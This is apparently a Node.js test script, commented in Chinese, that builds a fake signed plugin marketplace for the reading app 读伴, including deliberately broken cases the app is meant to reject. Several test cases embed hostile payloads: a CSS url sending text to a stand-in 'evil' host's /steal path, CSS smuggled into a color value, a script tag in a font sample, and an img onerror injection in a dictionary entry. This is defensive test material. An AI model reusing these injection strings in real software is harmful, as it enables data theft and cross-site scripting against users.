#!/usr/bin/env node
// 给读伴的自动测试造一个假市场（签好名的 index.json、插件文件，外加一个假书库网站的静态文件）。
//
//   node robot/devmarket.mjs --out <目录> --auto-key <b64种子> --human-key <b64种子>
//                            [--variant v1|v2|revoked] [--seq N] [--bad <情形>[,<情形>…]] [--now <时间>]
//
// 内容全是自己编的：三套皮肤、一个书库（网址在 books.duban-test.org，规矩不许 localhost，
// 读伴的测试把这个域名的请求转给本机的假服务，网站内容见 <目录>/site/）、两个读法包（带人工签名）。
// 第二步加的（也都在每个变体里）：一套带字体行距的主题、一个字体（极小的真字体文件，地址是 FONT_HOSTS 里的网站，
// 读伴的测试拦住请求、用 <目录>/font/ 里的文件冒充，网址 → 文件的对照见 fontFiles()）、一个带快问按钮的读法包、
// 一个维基文库书库、两个“要更新读伴才能用”的（不认识的种类 voice、needs 比现在高一级的主题，编号见 FUTURE_IDS）。
// 第三步加的：两本小词典（英译中一本、中文一本，词条都是自己编的；中文那本分两段），文件在 <目录>/dict/，网址 → 内容见 dictFiles()。
// --variant v2：每个插件出新版本，皮肤换了颜色，书库多要一个网站 *.duban-cdn.org（读伴应先问读者）；
// --variant revoked：在 v1 的基础上下架一个皮肤（hide）和书库（disable）。
// --bad 造坏的情况，读伴应当全部拒绝，情形见 BAD_CASES。
// 打印一行 JSON：两把测试公钥、书库网址、可用的情形。

import { mkdirSync, rmSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { approvalMessage, entryFile, FORMAT, entrySupported, indexProblems, manifestNeeds, RULES_LEVEL, SKIN_VARS, validateManifest } from "./rules.mjs";
import { parseArgs } from "./lib/args.mjs";
import { buildEntry, manifestBytes, orderManifest, serializeIndex } from "./lib/market.mjs";
import { generateKeys, publicKeyFromSeed, signBytes } from "./lib/sign.mjs";
import { prettyJson, sha256Hex } from "./lib/text.mjs";
import { writeDict } from "./lib/dictwrite.mjs";
import { makeTinyFont } from "./lib/tinyfont.mjs";
import { makeZip } from "./lib/zip.mjs";
import { T2S_PAIRS } from "./t2s-table.mjs";

export const TEST_LIBRARY_HOST = "books.duban-test.org";
export const TEST_LIBRARY_URL = `https://${TEST_LIBRARY_HOST}/opds/root.xml`;

/** 假字体固定在一个编出来的提交上；四个地址和真字体一样的写法，顺序也一样 */
const FONT_COMMIT = "0123456789abcdef0123456789abcdef01234567";
export const TEST_FONT_URLS = [
  ...["cdn", "fastly", "gcore"].map((h) => `https://${h}.jsdelivr.net/gh/duban-test/font@${FONT_COMMIT}/DubanTest.ttf`),
  `https://raw.githubusercontent.com/duban-test/font/${FONT_COMMIT}/DubanTest.ttf`,
];
/** 两本测试词典：编号、文件名、分几段 */
export const TEST_DICTS = { en: { id: "dict.duban-test-en", file: "duban-test-en.dict", parts: 1 }, zh: { id: "dict.duban-test-zh", file: "duban-test-zh.dict", parts: 2 } };
const dictUrls = (name) => [...["cdn", "fastly", "gcore"].map((h) => `https://${h}.jsdelivr.net/gh/duban-test/dicts@${FONT_COMMIT}/${name}`), `https://raw.githubusercontent.com/duban-test/dicts/${FONT_COMMIT}/${name}`];
/** 现在的读伴看不懂、要跳过的那两个（市场里不显示，页面底下说“另有 2 个插件要更新读伴才能用”） */
export const FUTURE_IDS = ["skin.duban-test-future", "voice.duban-test-future"];

export const BAD_CASES = {
  "bad-sig": "清单的签名是别的内容的签名（签名对不上）",
  "wrong-key": "清单是用另一把不认识的钥匙签的",
  "missing-sig": "没有 index.json.sig",
  "tampered-index": "签完名以后清单被改了一个字",
  "tampered-file": "皮肤的插件文件被改了一个字（指纹对不上）",
  "seq-back": "清单编号倒退（seq 比正常的小）",
  "no-approval": "读法包缺少人工签名",
  "bad-approval": "读法包的人工签名是自动钥匙签的（不是人工钥匙）",
  "extra-field": "皮肤的插件文件夹带了多余的一项 css（样式代码）",
  "style-code": "皮肤的颜色里夹带样式代码",
  "low-contrast": "皮肤的正文颜色和纸面几乎一样（看不清）",
  "lib-ip": "书库地址是 IP",
  "lib-localhost": "书库地址是本机",
  "lib-http": "书库地址是 http",
  "lib-undeclared": "书库地址不在它申报的网站里",
  "lib-pirate": "书库申报的网站在盗版名单里",
  "style-url": "读法包里带网址（人工签名是对的）",
  "type-swap": "清单说是皮肤，文件其实是书库",
  "domains-mismatch": "清单里书库的网站和文件里的不一样",
  "too-big": "插件文件超过 64 KB（清单里谎报了大小）",
  "font-host": "字体的下载地址不在允许的网站里（人工签名是对的）",
  "sample-markup": "字体的样字里夹带网页标签（人工签名是对的）",
  "dict-host": "词典的下载地址不在允许的网站里（人工签名是对的）",
  "dict-count": "词典的词条数和文件里的对不上（人工签名是对的；下载下来才看得出来）",
  "needs-wrong": "带字体行距的主题在清单里没写 needs（和插件文件对不上）",
  "bad-json": "清单不是正确的 JSON（签名是对的）",
};

// —— 自己编的内容 ——

/**
 * 假皮肤的颜色，按规矩里的顺序写：纸面、字、次要的字、最淡的字、线、边栏、边栏深一档、强调色、淡强调色、点中、划线、对、错、按钮上的字。
 * v2 是“出了新版本，换了几个颜色”
 */
const PALETTES = {
  "skin.duban-test-ink": {
    name: "测试墨夜",
    base: "dark",
    v1: ["#1d1f24", "#f7f9fb", "#a9afbc", "#707276", "#3d424d", "#262931", "#30343e", "#82aef0", "#313c4d", "#39475d", "#5a543f", "#9bcf8e", "#e5737a", "#1d1f24"],
    v2: ["#1a1c21", "#f7f9fb", "#a9afbc", "#6a6c6f", "#3c414b", "#24272e", "#2e323b", "#88b4f2", "#303a4b", "#39475c", "#58523d", "#9bcf8e", "#e5737a", "#1a1c21"],
  },
  "skin.duban-test-paper": {
    name: "测试宣纸",
    base: "light",
    v1: ["#f8f5ec", "#141310", "#6e6656", "#8b8982", "#d1c9b6", "#efeadd", "#e4ddca", "#2c5d93", "#d7ddde", "#cfd7da", "#d2c499", "#3d6e2f", "#a8432f", "#f8f5ec"],
    v2: ["#faf7ee", "#141310", "#6e6656", "#8c8a83", "#d1cab6", "#f0ebde", "#e5decb", "#2a5a90", "#d9dedf", "#d0d8db", "#d3c69b", "#3d6e2f", "#a8432f", "#faf7ee"],
  },
  "skin.duban-test-mint": {
    name: "测试薄荷",
    base: "light",
    v1: ["#eef6f2", "#0e1611", "#5d7468", "#828a86", "#c0d4ca", "#e2efe8", "#d3e6dc", "#2f6390", "#cfdee2", "#c8d9de", "#cac7a1", "#2f7046", "#b0413e", "#eef6f2"],
    v2: ["#edf6f1", "#0e1611", "#5d7468", "#828a85", "#bfd4c9", "#e1eee7", "#d2e5db", "#2d6090", "#cedee1", "#c7d8de", "#c9c7a0", "#2f7046", "#b0413e", "#edf6f1"],
  },
};

const STYLES = {
  "style.duban-test-quiet": {
    name: "测试：少说多问",
    label: "少说多问",
    hint: "回答尽量短，最后留一个小问题。",
    prompt: "这是测试用的读法。回答照常分【书里】【补充】，引原话用「」，一字不改。每次回答尽量短，在【补充】最后留一个小问题请读者想一想。",
  },
  "style.duban-test-plain": {
    name: "测试：大白话",
    label: "大白话",
    hint: "用最平常的话讲书里的意思。",
    prompt: "这是测试用的读法。回答照常分【书里】【补充】，引原话用「」，一字不改。少用术语，用最平常的话讲清意思，必要时在【补充】里打一个比方。",
  },
};

/** 第二步的：带快问按钮的读法包 */
const ASK_STYLES = {
  "style.duban-test-asks": {
    name: "测试：带快问",
    label: "带快问",
    hint: "多了两个快问按钮。",
    prompt: "这是测试用的读法。回答照常分【书里】【补充】，引原话用「」，一字不改。",
    asks: [
      { label: "打个比方", ask: "用一个生活里的比方讲讲这句话。" },
      { label: "换句话说", ask: "把这句话换一种更简单的说法。" },
    ],
  },
};

/** 假字体的样字：几个方块（和假字体里的字长得一样） */
function testSample() {
  const text = "读书如对故人";
  const path = [...text].map((_, i) => `M${i * 200 + 16} 16H${i * 200 + 184}V184H${i * 200 + 16}Z`).join("");
  return { text, width: text.length * 200, height: 200, path };
}

/** 假字体的文件：网址 → 内容。读伴的测试拦住这几个网址，用它回答 */
export function fontFiles() {
  const b = makeTinyFont({ chars: "读书如对故人一二三四五六七八九十的了是我你他在不有这那" });
  return Object.fromEntries(TEST_FONT_URLS.map((u) => [u, b]));
}

// —— 测试词典：释义全是自己编的，不取自任何词典 ——
const LONG_EN = Array.from({ length: 14 }, (_, i) => `${["n.", "v.", "a."][i % 3]} 第 ${i + 1} 个意思，测试用`).join("\n");
const LONG_ZH = Array.from({ length: 12 }, (_, i) => `${i + 1}. 第 ${i + 1} 層意思，測試用的長釋義，寫長一點好看看要不要收起來。`).join("\n");
const DICT_INFO = {
  en: { from: "en", to: "zh", title: "測試英漢小詞典", edition: "test-1", copyright: "讀伴測試自己編的詞條，沒有別人的版權。", licenseUrl: `https://raw.githubusercontent.com/duban-test/dicts/${FONT_COMMIT}/LICENSE` },
  zh: { from: "zh", to: "zh", title: "測試國語小詞典", edition: "test-2", copyright: "讀伴測試自己編的詞條（版本編號：test-2）。", licenseUrl: `https://raw.githubusercontent.com/duban-test/dicts/${FONT_COMMIT}/LICENSE`, notice: "使用說明：\n一、這是測試用的說明，不得轉為簡化字。\n二、請保留本說明。" },
};
const DICT_ENTRIES = {
  en: [
    { w: "run", r: ["rʌn"], t: "v. 跑，快步走\nn. 一段路程", forms: ["ran", "running", "runs"] },
    { w: "company", r: ["'kʌmpəni"], t: "n. 一群一起做事的人，公司", forms: ["companies"] },
    { w: "leave", t: "v. 走开，留下", forms: ["left", "leaves"] },
    { w: "left", t: "a. 左边的" },
    { w: "lamp", r: ["læmp"], t: "n. 灯" },
    { w: "keeper", t: "n. 看守的人" },
    { w: "lighthouse", t: "n. 灯塔" },
    { w: "set", t: LONG_EN },
    // 释义里夹着网页标签：读伴只能当纯文字显示
    { w: "ink", t: "n. 墨水 <img src=x onerror=window.__dictXss=1> <b>粗</b>" },
  ],
  zh: [
    { w: "燈塔", r: ["ㄉㄥ ㄊㄚˇ", "dēng tǎ"], t: "海邊給船指路的高塔。", x: [["相似詞", "導航塔"]] },
    { w: "後", r: ["ㄏㄡˋ", "hòu"], t: "時間較晚的，與「先」相對。" },
    { w: "后", r: ["ㄏㄡˋ", "hòu"], t: "古時候稱君主的妻子。" },
    { w: "乾", r: ["ㄍㄢ", "gān"], t: "沒有水分的。", alias: ["干"] },
    { w: "幹", r: ["ㄍㄢˋ", "gàn"], t: "做事。" },
    { w: "干", r: ["ㄍㄢ", "gān"], t: "牽連，關係到。" },
    { w: "磨坊", r: ["ㄇㄛˋ ㄈㄤ", "mò fāng"], t: "把穀子磨成粉的地方。" },
    { w: "記賬", t: "把錢的進出寫下來。" },
    { w: "老人", t: "年紀大的人。" },
    { w: "水聲", t: "水流動的聲音。" },
    { w: "慢慢", t: LONG_ZH, x: [["相反詞", "飛快"], ["附錄說明", "這一欄只在展開時顯示。"]] },
    { w: "不", r: ["ㄅㄨˋ", "bù"], t: "表示否定。" },
    { w: "亦", r: ["ㄧˋ", "yì"], t: "也，也是。" },
  ],
};

let dictCache = null;
/** 两本测试词典：{ en: { bytes, parts, body }, zh: … }，body 是插件文件里 dict 那一块 */
export function testDicts() {
  if (dictCache) return dictCache;
  dictCache = {};
  for (const [k, d] of Object.entries(TEST_DICTS)) {
    const info = DICT_INFO[k];
    const entries = DICT_ENTRIES[k];
    const bytes = writeDict({ info, entries, fold: k === "zh" ? T2S_PAIRS : "" });
    const step = Math.ceil(bytes.length / d.parts);
    const parts = Array.from({ length: d.parts }, (_, i) => bytes.subarray(i * step, (i + 1) * step));
    const name = (i) => (d.parts > 1 ? `${d.file}.${i + 1}` : d.file);
    const sample = entries[0];
    dictCache[k] = {
      bytes,
      parts,
      body: {
        ...info,
        entries: entries.length,
        samples: [{ word: sample.w, text: sample.t.split("\n")[0] }],
        file: { format: "duban-dict-1", size: bytes.length, sha256: sha256Hex(bytes), parts: parts.map((b, i) => ({ urls: dictUrls(name(i)), size: b.length, sha256: sha256Hex(b) })) },
      },
    };
  }
  return dictCache;
}

/** 测试词典的文件：网址 → 内容。读伴的测试拦住这几个网址，用它回答 */
export function dictFiles() {
  const out = {};
  for (const d of Object.values(testDicts())) d.body.file.parts.forEach((p, i) => p.urls.forEach((u) => (out[u] = d.parts[i])));
  return out;
}

function skinColors(arr) {
  return Object.fromEntries(SKIN_VARS.map((k, i) => [k, arr[i]]));
}

function manifests(variant) {
  const v2 = variant === "v2";
  const version = v2 ? "1.1.0" : "1.0.0";
  const out = [];
  for (const [id, p] of Object.entries(PALETTES)) {
    out.push({ format: FORMAT, id, type: "skin", version, name: p.name, author: "读伴测试", description: `测试用的${p.base === "dark" ? "深色" : "浅色"}皮肤。`, license: "CC0-1.0", skin: { base: p.base, colors: skinColors(v2 ? p.v2 : p.v1) } });
  }
  out.push({
    format: FORMAT,
    id: "library.duban-test",
    type: "library",
    version,
    name: "测试书库",
    author: "读伴测试",
    description: "测试用的书库，书都是自己编的。",
    homepage: `https://${TEST_LIBRARY_HOST}/`,
    license: "CC0-1.0",
    library: { url: TEST_LIBRARY_URL, domains: v2 ? ["*.duban-cdn.org", "*.duban-test.org"] : ["*.duban-test.org"], lang: ["zh"] },
  });
  for (const [id, s] of Object.entries(STYLES)) {
    out.push({ format: FORMAT, id, type: "readingStyle", version, name: s.name, author: "读伴测试", description: `测试用的读法包：${s.hint}`, license: "CC0-1.0", readingStyle: { label: s.label, prompt: s.prompt, hint: s.hint } });
  }
  const common = { format: FORMAT, version, author: "读伴测试", license: "CC0-1.0" };
  const pal = PALETTES["skin.duban-test-paper"];
  out.push({ ...common, id: "skin.duban-test-theme", type: "skin", name: "测试竹影", description: "测试用的阅读主题：换颜色，也换字体和行距。", skin: { base: pal.base, colors: { ...skinColors(v2 ? pal.v2 : pal.v1), paper: "#f3f6ea" }, typography: { font: "kaiti", lineHeight: v2 ? 2.2 : 2 } } });
  const font = Object.values(fontFiles())[0];
  out.push({
    ...common,
    id: "font.duban-test",
    type: "font",
    name: "测试方块体",
    description: `测试用的字体，每个字都是一个方块${v2 ? "（新版说明）" : ""}。`,
    license: "OFL-1.1",
    font: {
      family: "测试方块体",
      copyright: "读伴测试自己造的字体，没有别人的版权。",
      licenseUrl: "https://raw.githubusercontent.com/duban-test/font/main/OFL.txt",
      file: { urls: [...TEST_FONT_URLS], sha256: sha256Hex(font), size: font.length, format: "truetype" },
      sample: testSample(),
    },
  });
  out.push({
    ...common,
    id: "library.duban-test-wiki",
    type: "library",
    name: "测试维基文库",
    description: "测试用的维基文库书库，请求由测试拦住来回答。",
    library: { kind: "wikisource", url: "https://zh.wikisource.org/", domains: ["zh.wikisource.org"], lang: ["zh"], shelves: [{ title: "测试书单", pages: v2 ? ["磨坊記賬", "燈塔與船影", "山中旅記"] : ["磨坊記賬", "燈塔與船影"] }] },
  });
  for (const [id, s] of Object.entries(ASK_STYLES)) {
    out.push({ ...common, id, type: "readingStyle", name: s.name, description: `测试用的读法包：${s.hint}`, readingStyle: { label: s.label, prompt: s.prompt, hint: s.hint, asks: s.asks } });
  }
  for (const [k, d] of Object.entries(TEST_DICTS)) {
    const body = structuredClone(testDicts()[k].body);
    out.push({ ...common, id: d.id, type: "dict", name: body.title, description: `测试用的${k === "en" ? "英译中" : "中文"}小词典${v2 ? "（新版说明）" : ""}。`, license: "CC0-1.0", dict: body });
  }
  return out.map(orderManifest);
}

/** 给“更新的读伴”准备的两个插件：这一版读伴不认识、装不了，应当跳过它们，其余照常显示 */
function futureManifests() {
  const common = { format: FORMAT, version: "1.0.0", author: "读伴测试", license: "CC0-1.0" };
  const p = PALETTES["skin.duban-test-ink"];
  return [
    // 种类是认识的，只是用了以后才有的设置
    { ...common, id: FUTURE_IDS[0], type: "skin", name: "测试未来主题", description: "测试用：要更新读伴才能用的主题。", skin: { base: p.base, colors: skinColors(p.v1), typography: { font: "songti", lineHeight: 1.8, paperTexture: "linen" } } },
    // 种类本身就不认识
    { ...common, id: FUTURE_IDS[1], type: "voice", name: "测试未来朗读", description: "测试用：要更新读伴才能用的朗读声音。", voice: { speed: 1 } },
  ].map(orderManifest);
}

/** 假书库网站的静态文件（路径相对 https://books.duban-test.org/） */
export function siteFiles() {
  const B = `https://${TEST_LIBRARY_HOST}`;
  const atom = (body) => `<?xml version="1.0" encoding="utf-8"?>\n<feed xmlns="http://www.w3.org/2005/Atom" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:opds="http://opds-spec.org/2010/catalog">\n${body}\n</feed>\n`;
  const book = (n, title, author, year) => `<entry><id>urn:duban-test:${n}</id><title>${title}</title><author><name>${author}</name></author><dcterms:issued>${year}</dcterms:issued><dcterms:language>zh</dcterms:language><summary>测试用的书，内容是自己编的。</summary>
<link rel="http://opds-spec.org/acquisition/open-access" type="application/epub+zip" href="${B}/books/${n}.epub"/>
<link rel="http://opds-spec.org/acquisition/open-access" type="text/plain" href="${B}/books/${n}.txt"/></entry>`;
  const epub = (title, text) =>
    makeZip({
      mimetype: "application/epub+zip",
      "META-INF/container.xml": `<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`,
      "OEBPS/content.opf": `<?xml version="1.0" encoding="utf-8"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">urn:duban-test:${title}</dc:identifier><dc:title>${title}</dc:title><dc:language>zh</dc:language></metadata><manifest><item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/></manifest><spine><itemref idref="c1"/></spine></package>`,
      "OEBPS/nav.xhtml": `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>目录</title></head><body><nav epub:type="toc"><ol><li><a href="c1.xhtml">第一章</a></li></ol></nav></body></html>`,
      "OEBPS/c1.xhtml": `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>第一章</title></head><body><h1>第一章</h1><p>${text}</p></body></html>`,
    });
  const t1 = "河边有一座小磨坊，磨坊里住着一位爱记账的老人。他每天把水声记成数字，说水也有自己的脾气。";
  const t2 = "灯塔看守人在本子上画下每一艘经过的船，画到第一百艘时，他发现船的影子比船走得慢。";
  return {
    "opds/root.xml": atom(`<id>urn:duban-test:root</id><title>测试书库</title><updated>2026-12-18T00:00:00Z</updated>
<link rel="self" type="application/atom+xml;profile=opds-catalog;kind=navigation" href="${B}/opds/root.xml"/>
<link rel="search" type="application/opensearchdescription+xml" href="${B}/opds/search.xml"/>
<entry><id>urn:duban-test:new</id><title>最新的书</title><updated>2026-12-18T00:00:00Z</updated><link rel="subsection" type="application/atom+xml;profile=opds-catalog;kind=acquisition" href="${B}/opds/new.xml"/></entry>`),
    "opds/new.xml": atom(`<id>urn:duban-test:new</id><title>最新的书</title><updated>2026-12-18T00:00:00Z</updated>
${book(1, "磨坊记账", "林间", 1903)}
${book(2, "灯塔与船影", "海野", 1911)}`),
    "opds/search.xml": `<?xml version="1.0" encoding="utf-8"?>\n<OpenSearchDescription xmlns="http://a9.com/-/spec/opensearch/1.1/"><ShortName>测试书库</ShortName><Url type="application/atom+xml;profile=opds-catalog" template="${B}/opds/new.xml?q={searchTerms}"/></OpenSearchDescription>\n`,
    "books/1.epub": epub("磨坊记账", t1),
    "books/1.txt": `磨坊记账\n\n第一章\n\n${t1}\n`,
    "books/2.epub": epub("灯塔与船影", t2),
    "books/2.txt": `灯塔与船影\n\n第一章\n\n${t2}\n`,
  };
}

/** 造市场。返回 { files: { 相对路径: Buffer }, keys } */
export function buildDevMarket({ autoKey, humanKey, variant = "v1", seq, bad = [], now = "2026-12-18T03:00:00Z" }) {
  const has = (c) => bad.includes(c);
  for (const c of bad) if (!BAD_CASES[c]) throw new Error(`不认识的情形“${c}”，能用的有：${Object.keys(BAD_CASES).join("、")}`);
  const ms = manifests(variant === "v2" ? "v2" : "v1");
  const get = (id) => ms.find((m) => m.id === id);
  const lib = get("library.duban-test");
  const skin = get("skin.duban-test-paper");
  const style = get("style.duban-test-quiet");

  // 改插件文件本身的坏情况（之后照常算指纹、签名：清单是“真的”，只能靠读伴的规矩拦住）
  if (has("extra-field")) skin.css = "body{background:url(https://evil.duban-test.org/steal?text=)}";
  if (has("style-code")) skin.skin.colors.paper = "#ffffff;background:url(https://evil.duban-test.org/x)";
  if (has("low-contrast")) skin.skin.colors.ink = skin.skin.colors.paper === "#f8f5ec" ? "#f0ece0" : "#eeeeee";
  if (has("lib-ip")) lib.library.url = "https://93.184.216.34/opds/root.xml";
  if (has("lib-localhost")) lib.library.url = "https://localhost/opds/root.xml";
  if (has("lib-http")) lib.library.url = `http://${TEST_LIBRARY_HOST}/opds/root.xml`;
  if (has("lib-undeclared")) lib.library.url = "https://books.other-test.org/opds/root.xml";
  if (has("lib-pirate")) lib.library.domains = [...lib.library.domains, "*.libgen-mirror.org"];
  if (has("style-url")) style.readingStyle.prompt += "想了解更多请访问 https://evil.duban-test.org/ 。";

  const font = get("font.duban-test").font;
  if (has("font-host")) font.file.urls = ["https://fonts.duban-test.org/DubanTest.ttf"];
  if (has("sample-markup")) font.sample.path = 'M0 0H10"/><script>alert(1)</script><path d="M0 0';

  const dict = get(TEST_DICTS.en.id).dict;
  if (has("dict-host")) dict.file.parts[0].urls = ["https://dicts.duban-test.org/duban-test-en.dict"];
  if (has("dict-count")) dict.entries += 1;

  const files = {};
  const entries = [];
  const future = futureManifests();
  for (const m of [...ms, ...future]) {
    let bytes = manifestBytes(m);
    if (has("too-big") && m.id === skin.id) bytes = Buffer.concat([bytes.subarray(0, bytes.length - 2), Buffer.from(" ".repeat(70 * 1024) + "}\n")]);
    const e = buildEntry(m, bytes, { source: { kind: "own", url: "https://github.com/duban-test/duban-plugins" }, checks: [{ name: "格式", ok: true }, { name: "测试", ok: true, detail: "假市场" }], checkedAt: now });
    if (has("too-big") && m.id === skin.id) e.size = 1000;
    if (future.includes(m)) {
      e.needs = Math.max(RULES_LEVEL, manifestNeeds(m)) + 1;
      e.trust = "auto";
      // 以后的预览长什么样现在不知道，不写
      delete e.preview;
    }
    if (has("needs-wrong") && m.id === "skin.duban-test-theme") delete e.needs;
    if (e.trust === "human" && !has("no-approval")) {
      const signer = has("bad-approval") && m.id === style.id ? autoKey : humanKey;
      e.approval = { sig: signBytes(Buffer.from(approvalMessage(e), "utf8"), signer) };
    }
    files[entryFile(m.id, m.version)] = bytes;
    entries.push(e);
  }
  if (has("type-swap")) {
    const e = entries.find((x) => x.id === lib.id);
    e.type = "skin";
  }
  if (has("domains-mismatch")) entries.find((x) => x.id === lib.id).permissions = { domains: ["*.duban-test.org", "*.another-test.org"] };
  if (has("tampered-file")) {
    const p = entryFile(skin.id, skin.version);
    const b = Buffer.from(files[p]);
    const i = b.indexOf("测试");
    b.write("试", i, "utf8");
    files[p] = b;
  }

  const revoked = [];
  if (variant === "revoked") {
    revoked.push({ id: "skin.duban-test-mint", reason: "测试：这套皮肤下架了", level: "hide" }, { id: "library.duban-test", reason: "测试：查出这个书库有盗版书", level: "disable" });
  }
  const ix = {
    format: FORMAT,
    seq: has("seq-back") ? 3 : seq ?? (variant === "v2" ? 11 : variant === "revoked" ? 12 : 10),
    generatedAt: now,
    plugins: entries.filter((e) => !revoked.some((r) => r.id === e.id)).sort((a, b) => (a.id < b.id ? -1 : 1)),
    revoked,
  };
  let indexBytes = has("bad-json") ? Buffer.from(serializeIndex(ix).replace(/\}\n$/, "\n")) : Buffer.from(serializeIndex(ix));
  let sigKey = autoKey;
  if (has("wrong-key")) sigKey = generateKeys().seed;
  let sig = signBytes(indexBytes, sigKey);
  if (has("bad-sig")) sig = signBytes(Buffer.concat([indexBytes, Buffer.from(" ")]), autoKey);
  if (has("tampered-index")) indexBytes = Buffer.from(indexBytes.toString("utf8").replace("测试用的书库", "测试用的书屋"));
  files["index.json"] = indexBytes;
  if (!has("missing-sig")) files["index.json.sig"] = Buffer.from(sig + "\n");
  const keys = { auto: publicKeyFromSeed(autoKey), human: publicKeyFromSeed(humanKey) };
  files["keys.json"] = Buffer.from(prettyJson(keys));
  files[`font/${TEST_FONT_URLS[0].split("/").pop()}`] = Object.values(fontFiles())[0];
  for (const [u, b] of Object.entries(dictFiles())) files[`dict/${u.split("/").pop()}`] = b;
  for (const [p, b] of Object.entries(siteFiles())) files[`site/${p}`] = Buffer.isBuffer(b) ? b : Buffer.from(b);
  return { files, keys, index: ix };
}

/** 好的市场应该完全合规矩（测试里用；坏的情形本来就不合）。给更新的读伴准备的那两项，现在的规矩本来就看不懂，只核指纹 */
export function selfCheck(market) {
  const problems = indexProblems(JSON.parse(market.files["index.json"].toString("utf8")));
  for (const e of market.index.plugins) {
    const b = market.files[e.file];
    if (sha256Hex(b) !== e.sha256) problems.push(`${e.id} 指纹不对`);
    if (!entrySupported(e)) continue;
    const v = validateManifest(JSON.parse(b.toString("utf8")));
    if (!v.ok) problems.push(`${e.id}：${v.problems.join("；")}`);
  }
  return problems;
}

function main() {
  const { opts } = parseArgs(process.argv.slice(2));
  if (!opts.out || !opts["auto-key"] || !opts["human-key"]) throw new Error("用法：node robot/devmarket.mjs --out <目录> --auto-key <b64种子> --human-key <b64种子> [--variant v1|v2|revoked] [--seq N] [--bad <情形>]");
  const bad = opts.bad ? String(opts.bad).split(",").map((s) => s.trim()).filter(Boolean) : [];
  const m = buildDevMarket({ autoKey: opts["auto-key"], humanKey: opts["human-key"], variant: opts.variant || "v1", seq: opts.seq ? Number(opts.seq) : undefined, bad, now: opts.now || undefined });
  const out = resolve(opts.out);
  rmSync(join(out, "plugins"), { recursive: true, force: true });
  rmSync(join(out, "index.json.sig"), { force: true });
  for (const [p, b] of Object.entries(m.files)) {
    mkdirSync(join(out, p, ".."), { recursive: true });
    writeFileSync(join(out, p), b);
  }
  console.log(JSON.stringify({ autoPublicKey: m.keys.auto, humanPublicKey: m.keys.human, libraryUrl: TEST_LIBRARY_URL, libraryHost: TEST_LIBRARY_HOST, fontUrls: TEST_FONT_URLS, dictUrls: Object.keys(dictFiles()), future: FUTURE_IDS, seq: m.index.seq, plugins: m.index.plugins.map((e) => `${e.id}@${e.version}`), badCases: Object.keys(BAD_CASES) }));
}

if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  try {
    main();
  } catch (e) {
    console.error(`出错了：${e.message}`);
    process.exit(1);
  }
}
